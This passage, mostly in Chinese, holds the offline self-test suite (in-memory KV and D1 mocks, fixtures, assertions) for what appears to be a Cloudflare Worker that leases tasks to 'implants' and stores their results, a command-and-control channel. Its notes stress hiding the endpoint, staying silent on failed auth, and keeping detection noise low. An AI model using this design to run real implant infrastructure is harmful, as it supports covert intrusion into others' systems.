class FakeKV {
  constructor() {
    this.map = new Map();      // key -> { value: string, expiresAt: number|null }
    this.ttls = new Map();     // key -> 最近一次 put 的 expirationTtl（无则 null）
    this.getCount = 0;
    this.putCount = 0;
  }

  // get：输入 key 与类型字符串；过期或不存在返回 null，type==="json" 时解析 JSON 返回对象。
  async get(key, type) {
    this.getCount += 1;
    const entry = this.map.get(key);
    if (!entry) return null;
    // 惰性过期检查：到期即删除并视为未命中。
    if (entry.expiresAt !== null && Date.now() >= entry.expiresAt) {
      this.map.delete(key);
      return null;
    }
    return type === "json" ? JSON.parse(entry.value) : entry.value;
  }

  // put：输入 key、字符串 value 与可选 { expirationTtl }；expirationTtl<60 抛错模拟 Cloudflare KV 限制。
  async put(key, value, opts = {}) {
    this.putCount += 1;
    const ttl = opts && opts.expirationTtl !== undefined ? Number(opts.expirationTtl) : null;
    if (ttl !== null && (!Number.isInteger(ttl) || ttl < 60)) {
      throw new Error("KV expirationTtl must be integer >= 60");
    }
    // 存值与到期时刻；无 expirationTtl 的键 expiresAt 为 null（代表 q: 队列键不设 TTL）。
    this.map.set(key, { value: String(value), expiresAt: ttl !== null ? Date.now() + ttl * 1000 : null });
    this.ttls.set(key, ttl);
  }

  // snapshot：导出非过期的键值文本快照，供断言队列内容与 r: 键存在性。
  keys() {
    return Array.from(this.map.keys()).sort();
  }
}

// FakeD1：用 tasks/results 两个数组模拟 D1 表；只识别本卡 worker.js 使用的三类 SQL。
class FakeD1 {
  constructor() {
    this.tasks = [];           // { id, implant_id, payload, status, lease_until, created_at }
    this.results = [];         // { task_id, implant_id, payload, created_at }
    this.batchCalls = 0;       // env.DB.batch 被调用次数
    this.queriesExecuted = 0;  // batch 内实际执行的 SQL 语句总条数
    this.failNextBatch = false; // 注入下一次 batch 失败以验证原子回滚
  }

  // prepare：返回可 bind 的语句对象；SQL 文本本身由 bind 参数分离。
  prepare(sql) {
    return makeStmt(sql);
  }

  // batch：模拟 D1 事务批执行；任一语句失败时恢复执行前快照并重新抛错。
  async batch(stmts) {
    this.batchCalls += 1;
    this.queriesExecuted += stmts.length;
    // 深拷贝当前两表作为事务前快照（纯 JSON 数据可直接 JSON 序列化）。
    const snapTasks = JSON.stringify(this.tasks);
    const snapResults = JSON.stringify(this.results);
    try {
      // 故障注入分支：直接抛错走 catch 回滚路径，模拟执行中途失败。
      if (this.failNextBatch) {
        this.failNextBatch = false;
        throw new Error("injected d1 batch failure");
      }
      const out = [];
      for (const stmt of stmts) {
        // 压缩 SQL 空白后按语句前缀识别类型，对应 worker.js 中三条常量 SQL。
        const norm = stmt.sql.replace(/\s+/g, " ").trim();
        if (norm.startsWith("INSERT INTO results")) {
          // 参数顺序：task_id, implant_id, payload(JSON 字符串), created_at；ON CONFLICT 覆盖。
          const [taskId, implantId, payload, createdAt] = stmt.params;
          const idx = this.results.findIndex((r) => r.task_id === taskId);
          const row = { task_id: taskId, implant_id: implantId, payload, created_at: createdAt };
          if (idx >= 0) this.results[idx] = row; else this.results.push(row);
          out.push({ results: [], meta: { changes: 1 } });
        } else if (norm.startsWith("UPDATE tasks SET status='done'")) {
          // 参数顺序：task_id, implant_id；只更新 status='leased' 的行。
          const [taskId, implantId] = stmt.params;
          const row = this.tasks.find((t) => t.id === taskId && t.implant_id === implantId && t.status === "leased");
          if (row) { row.status = "done"; row.lease_until = null; }
          out.push({ results: [], meta: { changes: row ? 1 : 0 } });
        } else if (norm.startsWith("UPDATE tasks SET status='leased'")) {
          // 参数顺序：lease_until(ms), implant_id；子查询按 created_at 升序取最早 pending。
          const [leaseUntil, implantId] = stmt.params;
          const candidates = this.tasks
            .filter((t) => t.implant_id === implantId && t.status === "pending")
            .sort((a, b) => (a.created_at - b.created_at) || a.id.localeCompare(b.id));
          const picked = candidates.length > 0 ? candidates[0] : null;
          if (picked) { picked.status = "leased"; picked.lease_until = leaseUntil; }
          out.push({ results: picked ? [{ id: picked.id, payload: picked.payload }] : [], meta: { changes: picked ? 1 : 0 } });
        } else {
          // 未识别的 SQL 直接抛错，保证自检能发现 SQL 被误改。
          throw new Error("unsupported SQL in FakeD1");
        }
      }
      return out;
    } catch (err) {
      // 事务失败回滚：恢复两张表到批前状态，保证「结果与任务状态同成同败」断言可检验。
      this.tasks = JSON.parse(snapTasks);
      this.results = JSON.parse(snapResults);
      throw err;
    }
  }
}
```
条件：见卡头前提；`FakeKV` 与 `FakeD1` 仅在 Node.js 内存中运行，不读写磁盘数据库；`FakeD1` 的 SQL 匹配是本卡专用最小模型，不能替代真实 D1 的 SQL 语法解析（真实 SQL 语法与 `RETURNING` 行为以 `wrangler d1 migrations apply DB --local` 和 `wrangler dev --local` 的 SQLite 引擎为准）。
检测/噪声：无独立网络或外部文件行为，全部数据保存在自检进程堆内，进程退出即释放；`batchCalls`、`queriesExecuted`、`getCount`、`putCount` 只用于自检内部断言并在摘要中汇总输出，不写回存储。

### 11. `selftest.mjs`：动态加载 `worker.js`、请求构造与日志捕获

本段是 `selftest.mjs` 的第 4/6 段，提供测试夹具：`loadWorkerModule` 读取同目录 `worker.js` 源码并经 `data:text/javascript;base64,...` URL 动态 `import`，绕过 Node 在未声明 `"type":"module"` 时把 `.js` 当 CommonJS 的限制，确保被测代码就是实际拼合出的 `worker.js` 原文；`makePost` 构造指向 `http://127.0.0.1:8787` 的内存 `Request`（从不发起连接）；`callWorker` 在调用 `worker.fetch` 期间临时接管 `console.log/warn/error`，精确统计 Worker 是否写了应用日志。

```js
// selftest.mjs 第 4/6 段：worker.js 动态加载、Request 构造与日志捕获夹具
// loadWorkerModule：从脚本所在目录读取 worker.js 并通过 data: URL 动态 import 为 ES 模块。
// 输入无；返回模块的 default 导出对象；读取失败或导出缺 fetch 抛 E_VERIFY(3)。
async function loadWorkerModule() {
  const moduleUrl = new URL("./worker.js", import.meta.url);
  let sourceBuf;
  try {
    // import.meta.url 在 ESM 中指向本文件 file:// URL，URL 对象可直接传给 fs.readFileSync。
    sourceBuf = fs.readFileSync(moduleUrl);
  } catch (err) {
    throw new CheckError(EXIT_VERIFY, "E_VERIFY", "cannot read ./worker.js beside selftest.mjs");
  }
  // 非空检查：空文件说明拼合缺失，提前报错避免 import 后再困惑。
  if (!sourceBuf || sourceBuf.length === 0) {
    throw new CheckError(EXIT_VERIFY, "E_VERIFY", "worker.js is empty");
  }
  // 转 base64 后嵌入 data:text/javascript URL；worker.js 无相对导入，独立模块可完整自包含加载。
  const dataUrl = "data:text/javascript;base64," + sourceBuf.toString("base64");
  const mod = await import(dataUrl);
  if (!mod || !mod.default || typeof mod.default.fetch !== "function") {
    throw new CheckError(EXIT_VERIFY, "E_VERIFY", "worker.js must export default.fetch");
  }
  return mod.default;
}

// callWorker：调用一次 worker.fetch 并收集期间的全部 console.log/warn/error 文本。
// 返回 { res, logs }；finally 恢复原 console 方法，避免泄漏到后续自检或自检自身日志。
async function callWorker(worker, req, env) {
  const logs = [];
  const origLog = console.log;
  const origWarn = console.warn;
  const origErr = console.error;
  // Worker 的 logEvent 走 console.log；同时捕获 warn/error 以确保没有绕过 JSONL 的隐式输出。
  console.log = (...args) => { logs.push(args.map((x) => String(x)).join(" ")); };
  console.warn = (...args) => { logs.push("[warn] " + args.map((x) => String(x)).join(" ")); };
  console.error = (...args) => { logs.push("[error] " + args.map((x) => String(x)).join(" ")); };
  try {
    const res = await worker.fetch(req, env);
    return { res, logs };
  } finally {
    console.log = origLog;
    console.warn = origWarn;
    console.error = origErr;
  }
}

// hasLogEvent：在捕获的日志数组中查找指定 D02 event 字段名，返回布尔值。
function hasLogEvent(logs, eventName) {
  return logs.some((line) => line.includes('"event":"' + eventName + '"'));
}

// makePost：构造内存 Request；URL 固定以 127.0.0.1:8787 开头且从不 connect，仅供 Worker new URL 解析。
// opts 可覆盖 pathOverride、method、contentType（null 表示不设该头）、omitAuth、token、rawAuth、contentLength、noBody。
function makePost(cfg, body, opts = {}) {
  const path = opts.pathOverride !== undefined ? opts.pathOverride : cfg.uriPrefix;
  const url = "http://127.0.0.1:8787" + path;
  const headers = {};
  // Content-Type 默认 application/json，便于各负向用例单独覆盖。
  if (opts.contentType !== null) {
    headers["Content-Type"] = opts.contentType !== undefined ? opts.contentType : "application/json";
  }
  // Authorization 支持三种形态：完全自定义 rawAuth、完全省略 omitAuth、默认 Bearer + token。
  if (opts.rawAuth !== undefined) headers["Authorization"] = opts.rawAuth;
  else if (!opts.omitAuth) headers["Authorization"] = "Bearer " + (opts.token !== undefined ? opts.token : cfg.channelToken);
  if (opts.contentLength !== undefined) headers["Content-Length"] = String(opts.contentLength);

  const method = opts.method || "POST";
  // 普通对象转 JSON 字符串；字符串、Uint8Array 或 ReadableStream 原样作为 body。
  let payload = body;
  if (body !== null && typeof body === "object" &&
      !(body instanceof Uint8Array) && typeof body.getReader !== "function") {
    payload = JSON.stringify(body);
  }
  const init = { method, headers };
  // GET/HEAD 按 Fetch 规范不能携带请求体；流式 body 在 Node undici 中需显式 duplex:"half"。
  if (method !== "GET" && method !== "HEAD" && !opts.noBody) {
    init.body = payload;
    if (payload && typeof payload.getReader === "function") init.duplex = "half";
  }
  return new Request(url, init);
}

// makeEnv：构造一套 Worker env；默认给齐合法 [vars] 与合成测试 secret，再用 extra 覆盖所需后端绑定。
function makeEnv(cfg, extra = {}) {
  return {
    URI_PREFIX: cfg.uriPrefix,
    BACKEND: "d1",
    LEASE_SEC: String(cfg.leaseSec),
    TASK_TTL: String(cfg.taskTtl),
    CHANNEL_TOKEN: cfg.channelToken,
    ...extra,
  };
}

// makeTaskRow：构造 D1 tasks 行记录（字段名与 0001_init.sql 的列名一致）。
function makeTaskRow(id, implantId, payload, createdAt) {
  return { id, implant_id: implantId, payload, status: "pending", lease_until: null, created_at: createdAt };
}

// makeItem：构造 KV 队列数组元素 {id, payload}。
function makeItem(id, payload) {
  return { id, payload };
}
```
条件：见卡头前提；`loadWorkerModule` 要求 `worker.js` 与 `selftest.mjs` 位于同一目录（读者若只把本卡保存为 Markdown，需先把各代码块按文件名和段序还原成对应文件）；`makePost` 的 `http://127.0.0.1:8787` 只是构造 `Request.url` 的字符串基址，脚本不会对该地址或任何其他地址发起连接。
检测/噪声：`loadWorkerModule` 只读取本目录 `worker.js` 文件，不写盘；`callWorker` 替换和恢复全局 `console` 方法均发生在本进程内，不影响其他进程；构造 `Request` 对象不打开套接字、不产生回环 SYN 包。

### 12. `selftest.mjs`：D1 分支全场景断言套件

本段是 `selftest.mjs` 的第 5/6 段，实现 `runD1Suite(worker, cfg)`，逐项断言：非 POST/错路径回 404；三类 401 失败均为空体、`no-store` 且**捕获日志数组长度为 0**、D1 零调用；7 类 400/413 负向请求全部不触达 D1 `batch`；流式 chunked 超限（无 `Content-Length`）也返回 413；按 `created_at` 而非插入顺序原子租约、无任务 204 空体；结果先写 `results` + 标记 `done` + 租下一条任务在一次 `batch` 中提交；注入 D1 批失败时结果与状态回滚、返回 503 且日志不含异常原文。

```js
// selftest.mjs 第 5/6 段：D1 分支鉴权、限长、租约、批提交与回滚断言
// runD1Suite：运行 D1 分支全部自检场景；返回统计摘要对象供 main 记日志。
async function runD1Suite(worker, cfg) {
  // 固定合成任务 ID（均满足 16 位小写十六进制），T_BASE 为示意 epoch 毫秒。
  const T1 = "0f1e2d3c4b5a6978";
  const T2 = "1111111111111111";
  const T3 = "3333333333333333";
  const T_ROLL = "9999999999999999";
  const T_BASE = 1700000000000;

  const db = new FakeD1();
  // 故意先插晚创建的 T2、再插早创建的 T1，验证 SQL 按 created_at 而非插入顺序领取。
  db.tasks.push(makeTaskRow(T2, cfg.implantId, "lab-payload-2", T_BASE + 200));
  db.tasks.push(makeTaskRow(T1, cfg.implantId, "lab-payload-1", T_BASE + 100));
  const env = makeEnv(cfg, { BACKEND: "d1", DB: db });
  const bodyOf = (res) => res.json();

  // A. 路径与方法：带有效令牌但路径多后缀、或方法为 GET，均返回 404 且零 D1 batch 调用。
  const wrongPath = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }, { pathOverride: cfg.uriPrefix + "/x" }), env);
  assertTrue(wrongPath.res.status === 404 && db.batchCalls === 0, "wrong path must be 404 without D1");
  const wrongMethod = await callWorker(worker, makePost(cfg, null, { method: "GET" }), env);
  assertTrue(wrongMethod.res.status === 404 && db.batchCalls === 0, "GET must be 404 without D1");

  // B. 三类鉴权失败：缺头、非 Bearer、错误令牌；全部 401、0 字节空体、no-store、零应用日志、零 D1 调用。
  const authCases = [
    { omitAuth: true },
    { rawAuth: "Basic dGVzdC1vbmx5" },
    { token: "definitely-wrong-token-0123456789" },
  ];
  for (const opts of authCases) {
    const r = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }, opts), env);
    assertTrue(r.res.status === 401, "auth failure status must be 401");
    assertTrue((await r.res.text()) === "", "401 body must be empty");
    assertTrue(r.res.headers.get("cache-control") === "no-store", "401 must be no-store");
    assertTrue(r.logs.length === 0, "401 must not write any application log");
  }
  assertTrue(db.batchCalls === 0, "401 requests must never touch D1 batch");

  // C. 表驱动 7 类校验负向用例：每种都断言 HTTP 状态与响应体 err 短码，且全程 D1 batch 次数不变。
  const negCases = [
    { opts: { contentType: "text/plain" }, body: { implant_id: cfg.implantId }, status: 400, err: "E_TYPE" },
    { opts: { contentLength: "70000" }, body: { implant_id: cfg.implantId }, status: 413, err: "E_FRAME" },
    { opts: {}, raw: "{bad-json", status: 400, err: "E_JSON" },
    { opts: {}, raw: "\uFEFF" + JSON.stringify({ implant_id: cfg.implantId }), status: 400, err: "E_JSON" },
    { opts: {}, raw: "[]", status: 400, err: "E_JSON" },
    { opts: {}, body: { implant_id: "bad id!" }, status: 400, err: "E_ARG" },
    { opts: {}, body: { implant_id: cfg.implantId, result: { task_id: "bad", output: "x" } }, status: 400, err: "E_ARG" },
  ];
  const batchBeforeNeg = db.batchCalls;
  for (const nc of negCases) {
    const payload = nc.raw !== undefined ? nc.raw : nc.body;
    const r = await callWorker(worker, makePost(cfg, payload, nc.opts), env);
    assertTrue(r.res.status === nc.status, "negative case status mismatch: " + nc.err);
    const obj = await bodyOf(r.res);
    assertTrue(obj.err === nc.err && typeof obj.rc === "number", "negative short code mismatch: " + nc.err);
    assertTrue(r.res.headers.get("cache-control") === "no-store", "error response must be no-store");
  }
  // D2. 流式请求体无 Content-Length 预检依赖：用 ReadableStream 传 70000 字节仍须被限长读取拦为 413。
  const streamBody = new Response("x".repeat(70000)).body;
  const streamRes = await callWorker(worker, makePost(cfg, streamBody, {}), env);
  assertTrue(streamRes.res.status === 413, "oversized stream body must be 413");
  assertTrue(db.batchCalls === batchBeforeNeg, "all invalid bodies must not reach D1 batch");

  // D. 顺序租约：第一次应租到 created_at 更早的 T1，第二次租 T2，第三次队列无 pending 返回 204 空体。
  const lease1 = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), env);
  assertTrue(lease1.res.status === 200, "first lease status 200");
  const task1 = await bodyOf(lease1.res);
  assertTrue(task1.id === T1 && task1.payload === "lab-payload-1", "oldest created_at task leased first");
  const rowT1 = db.tasks.find((t) => t.id === T1);
  assertTrue(rowT1.status === "leased" && rowT1.lease_until > Date.now(), "lease_until written in ms");
  const lease2 = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), env);
  assertTrue(lease2.res.status === 200 && (await bodyOf(lease2.res)).id === T2, "second lease gets T2");
  const emptyPoll = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), env);
  assertTrue(emptyPoll.res.status === 204, "third poll must be 204 when no pending tasks");
  assertTrue((await emptyPoll.res.text()) === "", "204 body must be empty");
  assertTrue(emptyPoll.res.headers.get("cache-control") === "no-store" &&
    emptyPoll.res.headers.get("content-type") === null, "204 headers must be no-store and no content-type");
  assertTrue(hasLogEvent(emptyPoll.logs, "poll.empty"), "204 writes poll.empty log");

  // E. 结果 + 状态更新 + 新租约同一 batch：预置 T3 pending，回报 T1 结果，期望一次 batch 内完成 3 条 SQL。
  db.tasks.push(makeTaskRow(T3, cfg.implantId, "lab-payload-3", T_BASE + 300));
  const callsBefore = db.batchCalls, queriesBefore = db.queriesExecuted;
  const withResult = await callWorker(worker, makePost(cfg, {
    implant_id: cfg.implantId,
    result: { task_id: T1, output: "lab-result-text", rc: 0, ignored_key: "drop-me" },
  }), env);
  assertTrue(withResult.res.status === 200 && (await bodyOf(withResult.res)).id === T3, "result+lease returns T3");
  assertTrue(db.batchCalls - callsBefore === 1, "result+lease uses exactly one env.DB.batch");
  assertTrue(db.queriesExecuted - queriesBefore === 3, "batch executes 3 SQL statements (insert/update/lease)");
  assertTrue(db.results.length === 1 && db.results[0].task_id === T1, "result row inserted into results first");
  const storedResult = JSON.parse(db.results[0].payload);
  assertTrue(storedResult.output === "lab-result-text" && storedResult.ignored_key === undefined, "result whitelist sanitized");
  assertTrue(rowT1.status === "done" && rowT1.lease_until === null, "T1 marked done in same batch");
  assertTrue(hasLogEvent(withResult.logs, "result.stored") && hasLogEvent(withResult.logs, "task.leased"), "result and lease logs emitted");

  // F. 原子回滚与异常脱敏：注入下一次 batch 失败，结果 T_ROLL 不得落库，任务状态保持原样，503 不泄漏异常 message。
  const snapTasks = JSON.stringify(db.tasks), snapResults = JSON.stringify(db.results);
  db.failNextBatch = true;
  const failed = await callWorker(worker, makePost(cfg, {
    implant_id: cfg.implantId,
    result: { task_id: T_ROLL, output: "must-rollback" },
  }), env);
  assertTrue(failed.res.status === 503 && (await bodyOf(failed.res)).err === "E_INTERNAL", "d1 failure maps to 503 E_INTERNAL");
  assertTrue(failed.res.headers.get("retry-after") === "5" && failed.res.headers.get("cache-control") === "no-store", "503 retry headers");
  assertTrue(JSON.stringify(db.tasks) === snapTasks && JSON.stringify(db.results) === snapResults, "d1 batch rollback restored tables");
  assertTrue(hasLogEvent(failed.logs, "worker.backend_error"), "backend failure logged worker.backend_error");
  assertTrue(!failed.logs.some((l) => l.includes("injected d1 batch failure")), "internal exception message must not leak to logs");

  // G. 环境配置失败闭锁：TASK_TTL 低于 KV 最小 60 秒时 validateEnv 失败，直接 503 且不碰 D1。
  const badEnv = makeEnv(cfg, { BACKEND: "d1", DB: db, TASK_TTL: "30" });
  const beforeBadEnv = db.batchCalls;
  const badCfgRes = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), badEnv);
  assertTrue(badCfgRes.res.status === 503 && db.batchCalls === beforeBadEnv, "invalid TASK_TTL must fail closed at 503");
  assertTrue(hasLogEvent(badCfgRes.logs, "worker.config_invalid"), "config failure logs worker.config_invalid");

  return { leasedStatus: "200/204/401/400/413/503 verified", dbBatchCalls: db.batchCalls, d1Queries: db.queriesExecuted };
}
```
条件：见卡头前提；`runD1Suite` 依赖第 10 段的 `FakeD1` 与第 11 段夹具，`makePost` 中的流式请求体在 Node.js 20+ 支持 `duplex: "half"`；所有断言都在内存对象与内存 `Response` 上完成。
检测/噪声：自检运行时 Worker 的 `console.log` 被 `callWorker` 截获到局部数组，不会直接刷到调用者终端；自检进程自身只通过 `emitLog` 向 `stderr` 写阶段结果。测试结束后内存数据库随进程退出销毁，不在本机遗留数据库文件。

### 13. `selftest.mjs`：KV 轮转/TTL 套件、配置负向规则与 `main` 入口

本段是 `selftest.mjs` 的第 6/6 段（末段）。`runKvSuite` 断言 `q:` 队列按 A→B→A 轮转、队列键无 TTL；结果先写 `r:<TASK_ID>` 并带 `<TASK_TTL>`，对应任务从队列剔除，空队列 204 且计数正确；还验证 KV 写异常返回脱敏 503 和 `expirationTtl<60` 被模型拒绝。`runConfigChecks` 纯内存核对四层合并优先级与 `E_ARG`/`E_VERIFY` 分类。`main` 串联各套件并输出固定 stdout 摘要，受控错误与未知异常分别映射到对应 D02 退出码与 `fatal` 日志。

```js
// selftest.mjs 第 6/6 段：KV 套件、配置负向规则与 main 入口
// expectCheckError：断言同步函数 fn 抛出指定退出码与短码的 CheckError；未抛或码不符抛 E_VERIFY(3)。
function expectCheckError(fn, code, shortCode, label) {
  let thrown = null;
  try { fn(); } catch (err) { thrown = err; }
  assertTrue(thrown instanceof CheckError, label + " must throw CheckError");
  assertTrue(thrown.code === code && thrown.shortCode === shortCode, label + " wrong code or short code");
}

// runKvSuite：验证 KV 分支轮转、结果 TTL 键、剔除完成项、空队列 204 与异常脱敏。
async function runKvSuite(worker, cfg) {
  const KA = "aaaaaaaaaaaaaaaa";
  const KB = "bbbbbbbbbbbbbbbb";
  const K_BAD = "cccccccccccccccc";
  const kv = new FakeKV();
  const qKey = "q:" + cfg.implantId;
  // 通过模型自身播种初始队列 [A, B]，随后清零计数器只统计 Worker 产生的 KV 操作。
  await kv.put(qKey, JSON.stringify([makeItem(KA, "kv-payload-a"), makeItem(KB, "kv-payload-b")]));
  kv.getCount = 0;
  kv.putCount = 0;
  const env = makeEnv(cfg, { BACKEND: "kv", TASKS: kv });

  // 第 1 次轮询取 A 并把 A 转到队尾，队列变为 [B, A]；队列键未设 expirationTtl（值为 null）。
  const p1 = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), env);
  assertTrue(p1.res.status === 200 && (await p1.res.json()).id === KA, "kv first poll returns A");
  const qAfter1 = await kv.get(qKey, "json");
  assertTrue(qAfter1.length === 2 && qAfter1[0].id === KB && qAfter1[1].id === KA, "queue rotated to [B, A]");
  assertTrue(kv.ttls.get(qKey) === null, "queue key q: must not carry expirationTtl");
  // 纯取任务无 result 时 kv_ops=2（1 次 get + 1 次 put 写回转后的数组）。
  const p1Log = p1.logs.map((l) => JSON.parse(l)).find((o) => o.event === "task.leased");
  assertTrue(p1Log && p1Log.kv_ops === 2 && p1Log.backend === "kv", "pure kv poll records kv_ops=2");

  // 第 2 次轮询取 B，队列再转回 [A, B]，证明是轮转而非一次性弹出丢失。
  const p2 = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId }), env);
  assertTrue(p2.res.status === 200 && (await p2.res.json()).id === KB, "kv second poll returns B");
  const qAfter2 = await kv.get(qKey, "json");
  assertTrue(qAfter2[0].id === KA && qAfter2[1].id === KB, "queue rotated back to [A, B]");

  // 回报 A 的结果：先写 r:<KA> 带 <TASK_TTL>，从队列剔除 A 后剩 [B]，返回下一个任务 B（kv_ops=3）。
  const r1 = await callWorker(worker, makePost(cfg, {
    implant_id: cfg.implantId,
    result: { task_id: KA, output: "kv-result-a", rc: 0 },
  }), env);
  assertTrue(r1.res.status === 200 && (await r1.res.json()).id === KB, "after result A, next rotated task is B");
  assertTrue(kv.map.has("r:" + KA) && kv.ttls.get("r:" + KA) === cfg.taskTtl, "r: key written with task_ttl");
  assertTrue(JSON.parse(kv.map.get("r:" + KA).value).output === "kv-result-a", "r: value stores result json");
  assertTrue(hasLogEvent(r1.logs, "result.stored"), "kv result write emits result.stored log");
  const r1Log = r1.logs.map((l) => JSON.parse(l)).find((o) => o.event === "task.leased");
  assertTrue(r1Log && r1Log.kv_ops === 3, "kv result+rotate poll performs 3 kv ops");

  // 回报最后剩余的 B 结果：剔除后队列为空写回 "[]"，返回 204 空体与 no-store，且 r:<KB> 已写。
  const r2 = await callWorker(worker, makePost(cfg, {
    implant_id: cfg.implantId,
    result: { task_id: KB, output: "kv-result-b" },
  }), env);
  assertTrue(r2.res.status === 204 && (await r2.res.text()) === "", "last kv task finished returns 204 empty");
  assertTrue(r2.res.headers.get("cache-control") === "no-store", "kv 204 no-store header");
  assertTrue(kv.ttls.get("r:" + KB) === cfg.taskTtl && JSON.stringify(await kv.get(qKey, "json")) === "[]", "queue emptied and r:B persisted");

  // 未播种的 implant_id：get 返回 null 且无需写回，204 只产生 1 次 get、0 次 put（减少空轮询 KV 写放大）。
  const putsBeforeMissing = kv.putCount;
  const missing = await callWorker(worker, makePost(cfg, { implant_id: cfg.implantId + "-empty" }), env);
  assertTrue(missing.res.status === 204 && kv.putCount === putsBeforeMissing, "missing kv queue returns 204 with zero put");

  // KV 写异常：临时让 put 抛一次带内部细节的 Error，Worker 返回 503 且日志不含内部细节原文。
  const origPut = kv.put.bind(kv);
  kv.put = async () => { kv.put = origPut; throw new Error("kv-internal-path-detail-must-hide"); };
  const failRes = await callWorker(worker, makePost(cfg, {
    implant_id: cfg.implantId,
    result: { task_id: K_BAD, output: "x" },
  }), env);
  assertTrue(failRes.res.status === 503 && (await failRes.res.json()).err === "E_INTERNAL", "kv put failure maps to 503");
  assertTrue(hasLogEvent(failRes.logs, "worker.backend_error"), "kv failure logs worker.backend_error");
  assertTrue(!failRes.logs.some((l) => l.includes("kv-internal-path-detail-must-hide")), "kv error detail must not leak");

  // 模型约束核对：直接调用 KV put 传 expirationTtl=30（小于 60）应抛错，模拟 Cloudflare KV 行为。
  let lowTtlRejected = false;
  try { await kv.put("r:bad-ttl", "1", { expirationTtl: 30 }); } catch { lowTtlRejected = true; }
  assertTrue(lowTtlRejected, "kv expirationTtl below 60 must be rejected");
  return true;
}

// runConfigChecks：纯内存验证四层合并优先级、字段类型/范围错误分类与 CLI 禁项，不创建临时文件。
function runConfigChecks() {
  assertTrue(mergeText("cli", "env", "json", "def", "t") === "cli", "cli beats env");
  assertTrue(mergeText(undefined, "env", "json", "def", "t") === "env", "env beats json");
  assertTrue(mergeText(undefined, "", "json", "def", "t") === "json", "empty env falls through to json");
  assertTrue(mergeText(undefined, "", undefined, "def", "t") === "def", "fallback used when others absent");
  assertTrue(mergeInt(120, "60", 90, 86400, 60, 2592000, "task_ttl") === 120, "integer merge precedence");
  expectCheckError(() => mergeInt(undefined, undefined, true, 60, 1, 3600, "lease_sec"), 3, "E_VERIFY", "boolean json int");
  expectCheckError(() => mergeInt(undefined, undefined, 10, 60, 60, 2592000, "task_ttl"), 1, "E_ARG", "out-of-range int");
  expectCheckError(() => readJsonConfig(`./cskf-selftest-missing-${process.pid}.json`, true), 1, "E_ARG", "explicit missing config");
  expectCheckError(() => parseArgs(["--channel-token", "abc"]), 1, "E_ARG", "forbid cli token");
  expectCheckError(() => parseArgs(["--not-a-flag"]), 1, "E_ARG", "unknown cli flag");
  expectCheckError(() => parseArgs(["--task-ttl"]), 1, "E_ARG", "missing option value");
  expectCheckError(() => parseArgs(["--task-ttl", "30s"]), 1, "E_ARG", "non-digit ttl cli value");
  return true;
}

// main：自检总入口；--help 打印用法退出 0，默认或 --selftest 顺序跑 D1、KV、配置套件并写 stdout 摘要。
async function main(argv) {
  try {
    const opts = parseArgs(argv);
    if (opts.help) { usage(); return EXIT_OK; }
    // --selftest 可显式写出；未给模式参数时也默认执行完整离线自检。
    const cfg = loadSelfConfig(opts);
    emitLog("INFO", "selftest.begin", 0, "offline worker KV/D1 self-check begin (in-memory mocks, no network)");
    const worker = await loadWorkerModule();

    const d1Summary = await runD1Suite(worker, cfg);
    emitLog("INFO", "selftest.d1_ok", 0,
      `d1 suite ok: batch_calls=${d1Summary.dbBatchCalls} sql_queries=${d1Summary.d1Queries}`);
    process.stdout.write("self-check: d1 branch ok\n");

    await runKvSuite(worker, cfg);
    emitLog("INFO", "selftest.kv_ok", 0, "kv rotate, result ttl, 204 and error masking checks passed");
    process.stdout.write("self-check: kv branch ok\n");

    runConfigChecks();
    emitLog("INFO", "selftest.config_ok", 0, "config precedence and negative validation checks passed");
    process.stdout.write("self-check: config rules ok\n");

    emitLog("INFO", "selftest.ok", 0, "all offline worker KV/D1 self-checks passed");
    process.stdout.write("self-check ok\n");
    return EXIT_OK;
  } catch (err) {
    // 受控 CheckError 按自身 code 与 shortCode 输出；未知异常按 E_INTERNAL(2) 且不拼接异常 message。
    if (err instanceof CheckError) {
      emitLog("ERROR", "fatal", err.code, "self-check aborted", { err: `${err.shortCode}: ${err.detail}` });
      return err.code;
    }
    emitLog("ERROR", "fatal", EXIT_INTERNAL, "unexpected self-check exception", { err: "E_INTERNAL: unexpected error" });
    return EXIT_INTERNAL;
  }
}

// 顶层入口：使用 process.exitCode 而非 process.exit，保证 stdout 与 stderr 缓冲完整刷新后再退出。
process.exitCode = await main(process.argv.slice(2));
```
条件：见卡头前提；运行方式是把全部 6 段拼合保存为 `selftest.mjs` 并与 `worker.js` 放在同一目录后执行 `node selftest.mjs`（或 `node selftest.mjs --selftest`）；自检不读取也不修改 `.dev.vars`、`wrangler.toml` 或任何远端 Cloudflare 资源。
检测/噪声：`runKvSuite` 与 `runConfigChecks` 全部在内存中完成，唯一文件访问是 `loadSelfConfig` 尝试读默认 `./cskf.json`（不存在时只记一条 WARN 跳过）和 `loadWorkerModule` 只读同目录 `worker.js`；无监听端口、无外发网络连接，进程退出后无持久状态残留。

## 预期行为与失败分支

完整调用链（`worker.js`）：

1. **鉴权前短路**：`validateEnv` 先检查 `URI_PREFIX`、`BACKEND`、`LEASE_SEC`（1–3600）、`TASK_TTL`（60–2592000）、`CHANNEL_TOKEN`（16–256 字符白名单）与所选存储绑定句柄；不合规直接回 503 统一 JSON 错误体（`E_INTERNAL`）并记 `worker.config_invalid`。接着非 `POST` 或 `pathname !== URI_PREFIX` 回 404 `E_NOT_FOUND`。这两步都在令牌检查之前，用于配置闭锁与隐藏端点形状。
2. **鉴权与请求体闸门**：`Authorization` 不符合 `Bearer <非空串>` 或与 `env.CHANNEL_TOKEN` 的 SHA-256 摘要不一致时，回 401（`WWW-Authenticate: Bearer`、`Cache-Control: no-store`、0 字节体），**零 `console` 输出、零 D1 查询、零 KV 操作、零请求体读取**。通过后依次检查 Content-Type（400 `E_TYPE`）、`Content-Length` 与流式字节上限（413 `E_FRAME`）、JSON 语法/BOM/UTF-8/顶层对象（400 `E_JSON`）与 `implant_id`/`result` 结构（400 `E_ARG`）。
